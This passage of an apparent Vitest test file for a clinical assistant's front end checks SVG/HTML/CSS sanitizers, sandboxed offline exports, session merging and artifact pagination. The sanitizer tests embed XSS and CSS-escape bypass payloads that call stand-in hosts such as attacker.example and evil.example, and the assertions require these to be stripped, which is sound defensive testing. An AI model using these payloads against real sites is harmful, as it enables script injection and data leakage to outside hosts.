        <a href="javascript:alert(3)"><rect class="bar" x="10" y="10" width="80" height="40" onclick="alert(4)" /></a>
        <image href="https://attacker.example/track.png" width="10" height="10" />
        <use xlink:href="https://attacker.example/external.svg#icon" />
        <text x="10" y="90">WBC 趋势</text>
      </svg>
    `
    const safeSvg = sanitizeSvgForStandaloneExport(maliciousSvg)
    expect(safeSvg).toContain('xmlns="http://www.w3.org/2000/svg"')
    expect(safeSvg).toContain('WBC 趋势')
    expect(safeSvg).toContain('url(#g1)')
    expect(safeSvg).not.toContain('<script')
    expect(safeSvg).not.toContain('foreignObject')
    expect(safeSvg).not.toContain('onload')
    expect(safeSvg).not.toContain('onclick')
    expect(safeSvg).not.toContain('javascript:')
    expect(safeSvg).not.toContain('attacker.example')
    expect(safeSvg).not.toContain('@import')
  })

  it('decodes CSS escapes and comments in exported SVG styles and sanitizes presentation url() attributes', () => {
    const escapedSvg = `
      <svg viewBox="0 0 200 120">
        <defs><linearGradient id="ok_grad"><stop offset="0%" stop-color="#0f766e" /></linearGradient></defs>
        <style>
          @\\69mport "https://attacker.example/escaped.css";
          .a { fill: u\\72l(https://attacker.example/leak?x=1); }
          .b { background: u/**/rl("https://attacker.example/comment.png"); }
          .c { fill: url(#ok_grad); }
        </style>
        <rect style="fill: u\\000072 l(https://attacker.example/inline.png); background: \\69mage-set(url(https://attacker.example/is.png))" width="40" height="40" />
        <circle fill="url(https://attacker.example/attr.svg#p)" filter="u\\72l(https://attacker.example/attr-escaped)" cx="50" cy="50" r="10" />
        <rect class="c" fill="url(#ok_grad)" x="10" y="10" width="20" height="20" />
      </svg>
    `
    const safeSvg = sanitizeSvgForStandaloneExport(escapedSvg)
    expect(safeSvg).not.toContain('attacker.example')
    expect(safeSvg).not.toContain('image-set(')
    expect(safeSvg).not.toContain('@import')
    expect(safeSvg).toContain('url(#ok_grad)')
  })

  it('keeps newer streaming SSE snapshots ahead of equal-shaped delayed HTTP responses', () => {
    const baseSession = {
      sessionId: 'sess-merge-1',
      conversationId: 1,
      kind: 'clinician-assistant' as const,
      title: '测试会话',
      status: 'running' as const,
      scope: {
        workspaceId: 'ws-default',
        epoch: 'epoch-1',
        roleCode: 'outpatient_doctor',
        encounterId: null,
        caseId: null,
        patientId: null,
      },
      careSetting: 'general' as const,
      forkedFromSessionId: null,
      lastError: null,
      createdAt: '2026-11-30T12:00:00.000Z',
      updatedAt: '2026-11-30T12:00:01.000Z',
      messageCount: 2,
      autoCompact: true,
      presentationEnabled: true,
      customInstructions: null,
    }
    const baseMessageMeta = {
      entryId: null,
      stopReason: null,
      errorMessage: null,
      streaming: true,
    }
    const sseSnapshot = {
      session: { ...baseSession, updatedAt: '2026-11-30T12:00:02.000Z' },
      messages: [
        { ...baseMessageMeta, id: 'm1', role: 'user' as const, streaming: false, blocks: [{ type: 'text' as const, text: 'hi' }], createdAt: '2026-11-30T12:00:00.000Z' },
        { ...baseMessageMeta, id: 'm2', role: 'assistant' as const, blocks: [{ type: 'text' as const, text: '已经流式输出了更长的临床分析内容' }], createdAt: '2026-11-30T12:00:01.000Z' },
      ],
      canRetryLatest: false,
    }
    const delayedHttp = {
      session: { ...baseSession, updatedAt: '2026-11-30T12:00:01.000Z' },
      messages: [
        { ...baseMessageMeta, id: 'm1', role: 'user' as const, streaming: false, blocks: [{ type: 'text' as const, text: 'hi' }], createdAt: '2026-11-30T12:00:00.000Z' },
        { ...baseMessageMeta, id: 'm2', role: 'assistant' as const, blocks: [{ type: 'text' as const, text: '已经流式' }], createdAt: '2026-11-30T12:00:01.000Z' },
      ],
      canRetryLatest: false,
    }
    expect(mergeNewerSessionDetail(sseSnapshot, delayedHttp)).toBe(sseSnapshot)
    expect(mergeNewerSessionDetail(delayedHttp, sseSnapshot)).toBe(sseSnapshot)
  })

  it('isolates offline HTML exports inside a sandboxed srcdoc iframe under outer frame-src none CSP while preserving @ui-sdk/web and defense-in-depth lockdown', async () => {
    const uiSdkMod = await import('virtual:clinmesh-ui-sdk-web-raw')
    expect(typeof uiSdkMod.default).toBe('string')
    expect(uiSdkMod.default.length).toBeGreaterThan(10_000)

    const hostileHtml = `
      <style>
        .x { background: -webkit-image-set(url("https://attacker.example/a.png") 1x); -moz-binding: url("https://attacker.example/xbl.xml"); }
        .y { background: u\\72l("https://attacker.example/escaped.png"); behavior: url(https://attacker.example/htc); }
        .z { behavior/\\*x*/: url("https://attacker.example/bypass.htc"); -moz-binding\\2f *x*\\2f : url("https://attacker.example/bypass.xml"); }
      </style>
      <div onclick="alert(1)" style="background: -webkit-image-set(url(https://attacker.example/inline.png)); -moz-binding: url(x); behavior/\\*x*/: url(https://attacker.example/inline.htc)">
        <ui-tabs value="a"><ui-tab-panel value="a">临床指标 "quote" &amp; &lt;/iframe&gt;</ui-tab-panel></ui-tabs>
        <img src="https://attacker.example/track.png" srcset="https://attacker.example/p.png 1x, https://attacker.example/p2.png 2x" onerror="alert(2)" />
        <picture><source srcset="https://attacker.example/pic.webp 1x" /><img src="data:image/png;base64,iVBORw0KGgo=" /></picture>
        <audio id="ok-audio" src="data:audio/wav;base64,UklGRg=="></audio>
        <audio id="bad-audio" src="https://attacker.example/track.mp3"></audio>
        <video id="ok-video" poster="data:image/png;base64,iVBORw0KGgo="><source id="ok-video-src" src="data:video/mp4;base64,AAAA" /><source id="bad-video-src" src="data:text/html;base64,PHNjcmlwdD4=" /></video>
        <video id="bad-poster-video" poster="data:image/svg+xml;base64,PHN2Zz4=" src="data:image/png;base64,iVBORw0KGgo="></video>
        <a id="ext" href="https://attacker.example/phish" target="_blank">外链</a>
        <iframe src="https://attacker.example/frame"></iframe>
        <svg><rect fill="u\\72l(https://attacker.example/svg.png)" /></svg>
      </div>
      <script src="https://attacker.example/evil.js"></script>
      <script>window.__userWidgetRan = "ok";</script>
    `
    const exported = buildOfflineStandaloneHtml({
      title: '离线安全验证',
      html: hostileHtml,
      uiSdkWebCode: uiSdkMod.default,
    })

    const outerDoc = new DOMParser().parseFromString(exported, 'text/html')
    const outerCsp = outerDoc.querySelector('meta[http-equiv="Content-Security-Policy"]')?.getAttribute('content') ?? ''
    expect(outerCsp).toContain("default-src 'none'")
    expect(outerCsp).toContain("connect-src 'none'")
    expect(outerCsp).toContain("frame-src 'none'")
    expect(outerCsp).toContain("child-src 'none'")
    expect(outerCsp).toContain("form-action 'none'")
    expect(outerCsp).toContain("base-uri 'none'")

    // Outer document must NEVER run model inline scripts directly — only the static resize listener
    const outerScripts = Array.from(outerDoc.querySelectorAll('script')).map(s => s.textContent ?? '')
    expect(outerScripts).toHaveLength(1)
    expect(outerScripts[0]).toContain('installOfflineFrameResizeListener')
    expect(outerScripts[0]).not.toContain('__userWidgetRan')

    // Model markup and inline scripts live strictly inside <iframe id="cm-export-frame" sandbox="allow-scripts" srcdoc="...">
    const exportFrame = outerDoc.querySelector('iframe#cm-export-frame')
    expect(exportFrame).not.toBeNull()
    expect(exportFrame?.getAttribute('sandbox')).toBe('allow-scripts')
    expect(exportFrame?.getAttribute('referrerpolicy')).toBe('no-referrer')

    const srcdoc = exportFrame?.getAttribute('srcdoc') ?? ''
    expect(srcdoc.length).toBeGreaterThan(10_000)
    expect(exported).not.toContain('attacker.example')
    expect(srcdoc).not.toContain('attacker.example')

    const innerDoc = new DOMParser().parseFromString(srcdoc, 'text/html')
    const innerCsp = innerDoc.querySelector('meta[http-equiv="Content-Security-Policy"]')?.getAttribute('content') ?? ''
    expect(innerCsp).toContain("frame-src 'none'")
    expect(innerCsp).toContain("connect-src 'none'")

    const innerBody = innerDoc.querySelector('#cm-exp-root')?.innerHTML ?? ''
    expect(innerBody).not.toContain('onclick')
    expect(innerBody).not.toContain('onerror')
    expect(innerBody).not.toContain('<iframe')
    expect(innerBody).not.toContain('target="_blank"')
    expect(innerBody).not.toContain('-webkit-image-set(')
    expect(innerBody).not.toContain('-moz-binding:')
    expect(innerBody).not.toContain('behavior:')
    expect(innerBody).not.toContain('srcset=')
    expect(innerBody).toContain('data:image/png;base64,iVBORw0KGgo=')
    expect(innerBody).toContain('<ui-tabs')
    expect(innerBody).toContain('临床指标 "quote"')
    expect(innerDoc.querySelector('#ok-audio')?.getAttribute('src')).toBe('data:audio/wav;base64,UklGRg==')
    expect(innerDoc.querySelector('#bad-audio')?.hasAttribute('src')).toBe(false)
    expect(innerDoc.querySelector('#ok-video')?.getAttribute('poster')).toBe('data:image/png;base64,iVBORw0KGgo=')
    expect(innerDoc.querySelector('#ok-video-src')?.getAttribute('src')).toBe('data:video/mp4;base64,AAAA')
    expect(innerDoc.querySelector('#bad-video-src')?.hasAttribute('src')).toBe(false)
    expect(innerDoc.querySelector('#bad-poster-video')?.hasAttribute('poster')).toBe(false)
    expect(innerDoc.querySelector('#bad-poster-video')?.hasAttribute('src')).toBe(false)

    expect(srcdoc).toContain('lockSandboxEnvironment')
    expect(srcdoc).toContain('installOfflineHeightReporter')
    expect(srcdoc).toContain('window.__userWidgetRan = "ok";')
    expect(srcdoc.indexOf('lockSandboxEnvironment')).toBeLessThan(srcdoc.indexOf('window.__userWidgetRan = "ok";'))
  })

  it('rejects dangerous widget theme variables and sanitizes live runtime CSS/SVG attributes', () => {
    for (const bad of [
      '#fff; }</style><script>alert(1)</script>',
      '-webkit-image-set("a.png" 1x)',
      '-moz-binding: url(x)',
      'behavior: url(x)',
      'red /* comment */',
      'red\n--evil: 1',
      'u\\72l(https://evil.example)',
    ]) {
      expect(isSafeWidgetThemeVarValue(bad), bad).toBe(false)
    }
    expect(isSafeWidgetThemeVarValue('#0f766e')).toBe(true)
    expect(isSafeWidgetThemeVarValue('ui-sans-serif, system-ui, "PingFang SC", sans-serif')).toBe(true)

    const css = sanitizeWidgetCssText(
      '.a { background: -webkit-image-set(url(https://evil.example/a.png)); -moz-binding: url(x); behavior: url(y); behavior/\\*x*/: url(https://evil.example/z.htc); -moz-binding\\2f *x*\\2f : url(https://evil.example/z.xml); background-image: u/**/\\72l(https://evil.example/b.png); } @namespace svg url(https://evil.example); </style><script>x</script>',
      { allowRasterData: true },
    )
    expect(css).not.toContain('evil.example')
    expect(css).not.toContain('-webkit-image-set(')
    expect(css).not.toContain('-moz-binding:')
    expect(css).not.toContain('behavior:')
    expect(css).not.toContain('@namespace')
    expect(css).not.toContain('</style>')

    const container = document.createElement('div')
    container.innerHTML = `
      <div style="background: -webkit-image-set(url(https://evil.example/s.png)); -moz-binding\\2f *x*\\2f : url(x); behavior/\\*x*/: url(y)"></div>
      <svg><rect filter="u\\72l(https://evil.example/f.svg)" fill="url(#safe_grad)"></rect><image href="data:image/svg+xml;base64,PHN2Zz4=" /></svg>
      <img id="bad-srcset" src="https://evil.example/img.png" srcset="https://evil.example/p.png 1x" />
      <source id="bad-source" srcset="https://evil.example/s.png 1x, https://evil.example/s2.png 2x" />
      <img id="good-srcset" srcset="data:image/png;base64,iVBORw0KGgo= 1x" />
      <audio id="live-audio" src="data:audio/webm;codecs=opus;base64,AAAA"><source id="live-audio-src" src="data:audio/mpeg;base64,BBBB" /></audio>
      <video id="live-video" poster="data:image/webp;base64,CCCC" src="data:video/webm;base64,DDDD"><source id="live-video-src" src="data:video/mp4;base64,EEEE" /></video>
      <a href="https://evil.example/link" target="_blank">Link</a>
    `
    sanitizeWidgetContainerTree(container, { mode: 'live-runtime' })
    expect(container.innerHTML).not.toContain('evil.example')
    expect(container.innerHTML).not.toContain('image/svg+xml')
    expect(container.innerHTML).not.toContain('-moz-binding:')
    expect(container.innerHTML).not.toContain('behavior:')
    expect(container.querySelector('#bad-srcset')?.hasAttribute('srcset')).toBe(false)
    expect(container.querySelector('#bad-source')?.hasAttribute('srcset')).toBe(false)
    expect(container.querySelector('#good-srcset')?.getAttribute('srcset')).toBe('data:image/png;base64,iVBORw0KGgo= 1x')
    expect(container.querySelector('#live-audio')?.getAttribute('src')).toBe('data:audio/webm;codecs=opus;base64,AAAA')
    expect(container.querySelector('#live-audio-src')?.getAttribute('src')).toBe('data:audio/mpeg;base64,BBBB')
    expect(container.querySelector('#live-video')?.getAttribute('poster')).toBe('data:image/webp;base64,CCCC')
    expect(container.querySelector('#live-video')?.getAttribute('src')).toBe('data:video/webm;base64,DDDD')
    expect(container.querySelector('#live-video-src')?.getAttribute('src')).toBe('data:video/mp4;base64,EEEE')
    expect(container.innerHTML).toContain('url(#safe_grad)')
    expect(container.querySelector('a')?.getAttribute('href')).toBe('#')
    expect(container.querySelector('a')?.hasAttribute('target')).toBe(false)
  })

  it('loads additional artifact versions via cursor pagination when nextCursor is returned (#640)', async () => {
    const requestedCursors: Array<string | null> = []
    const fetchSpy = vi.spyOn(globalThis, 'fetch').mockImplementation(async (input) => {
      const rawUrl = typeof input === 'string' ? input : input instanceof URL ? input.toString() : input.url
      const url = new URL(rawUrl, 'http://localhost')

      if (url.pathname === '/api/artifacts/art_0123456789ab') {
        return new Response(JSON.stringify({
          artifact: {
            artifactId: 'art_0123456789ab',
            workspaceId: 'workspace-demo',
            epoch: 'epoch-1',
            roleCode: 'outpatient-doctor',
            actorId: 'actor-doctor-1',
            encounterId: null,
            caseId: null,
            patientId: null,
            originatingSessionId: 'asess-1',
            originatingCallId: 'call-1',
            kind: 'markdown',
            title: '分页历史测试产物',
            currentVersionId: 'artv_00000003cccccccc',
            currentRevision: 3,
            runtimeVersion: WIDGET_RUNTIME_VERSION,
            archivedAt: null,
            createdAt: '2026-11-29T08:00:00Z',
            updatedAt: '2026-11-29T10:00:00Z',
          },
          latestVersion: {
            versionId: 'artv_00000003cccccccc',
            artifactId: 'art_0123456789ab',
            revision: 3,
            parentVersionId: 'artv_00000002bbbbbbbb',
            restoredFromVersionId: null,
            title: '分页历史测试产物',
            language: 'markdown',
            runtimeVersion: WIDGET_RUNTIME_VERSION,
            sources: [],
            contentHash: 'ccc123',
            contentBytes: 64,
            actorId: 'actor-doctor-1',
            sourceSessionId: 'asess-1',
            createdAt: '2026-11-29T10:00:00Z',
            content: '## 第三版正文',
          },
        }), { status: 200, headers: { 'content-type': 'application/json' } })
      }
      if (url.pathname === '/api/artifacts/art_0123456789ab/versions') {
        const cursor = url.searchParams.get('cursor')
        requestedCursors.push(cursor)
        if (cursor === 'rev:2') {
          return new Response(JSON.stringify({
            artifactId: 'art_0123456789ab',
            versions: [
              {
                versionId: 'artv_00000001aaaaaaaa',
                artifactId: 'art_0123456789ab',
                revision: 1,
                parentVersionId: null,
                restoredFromVersionId: null,
                title: '分页历史测试产物',
                language: 'markdown',
                runtimeVersion: WIDGET_RUNTIME_VERSION,
                sources: [],
                contentHash: 'aaa123',
                contentBytes: 40,
                actorId: 'actor-doctor-1',
                sourceSessionId: 'asess-1',
                createdAt: '2026-11-29T08:00:00Z',
              },
            ],
            total: 3,
            nextCursor: null,
          }), { status: 200, headers: { 'content-type': 'application/json' } })
        }
        return new Response(JSON.stringify({
          artifactId: 'art_0123456789ab',
          versions: [
            {
              versionId: 'artv_00000003cccccccc',
              artifactId: 'art_0123456789ab',
              revision: 3,
              parentVersionId: 'artv_00000002bbbbbbbb',
              restoredFromVersionId: null,
              title: '分页历史测试产物',
              language: 'markdown',
              runtimeVersion: WIDGET_RUNTIME_VERSION,
              sources: [],
              contentHash: 'ccc123',
              contentBytes: 64,
              actorId: 'actor-doctor-1',
              sourceSessionId: 'asess-1',
              createdAt: '2026-11-29T10:00:00Z',
            },
            {
              versionId: 'artv_00000002bbbbbbbb',
              artifactId: 'art_0123456789ab',
              revision: 2,
              parentVersionId: 'artv_00000001aaaaaaaa',
              restoredFromVersionId: null,
              title: '分页历史测试产物',
              language: 'markdown',
              runtimeVersion: WIDGET_RUNTIME_VERSION,
              sources: [],
              contentHash: 'bbb123',
              contentBytes: 50,
              actorId: 'actor-doctor-1',
              sourceSessionId: 'asess-1',
              createdAt: '2026-11-29T09:00:00Z',
            },
          ],
          total: 3,
          nextCursor: 'rev:2',
        }), { status: 200, headers: { 'content-type': 'application/json' } })
      }
      return new Response('{}', { status: 404 })
    })

    const queryClient = new QueryClient({
      defaultOptions: { queries: { retry: false }, mutations: { retry: false } },
    })
    const { unmount } = render(
      <QueryClientProvider client={queryClient}>
        <ArtifactPanel
          artifactId="art_0123456789ab"
          initialVersionId={null}
          layout="overlay"
          onClose={vi.fn()}
          zh
        />
      </QueryClientProvider>,
    )

    try {
      await waitFor(() => {
        expect(screen.getByText('分页历史测试产物')).toBeTruthy()
      })
      fireEvent.click(screen.getByRole('button', { name: '版本历史' }))
      const loadMoreBtn = await screen.findByTestId('artifact-versions-load-more')
      expect(loadMoreBtn.textContent).toContain('2/3')
      fireEvent.click(loadMoreBtn)

      await waitFor(() => {
        expect(screen.getByText('v1')).toBeTruthy()
        expect(screen.queryByTestId('artifact-versions-load-more')).toBeNull()
      })
      expect(requestedCursors).toEqual([null, 'rev:2'])
    } finally {
      unmount()
      queryClient.clear()
      fetchSpy.mockRestore()
    }
  })
})
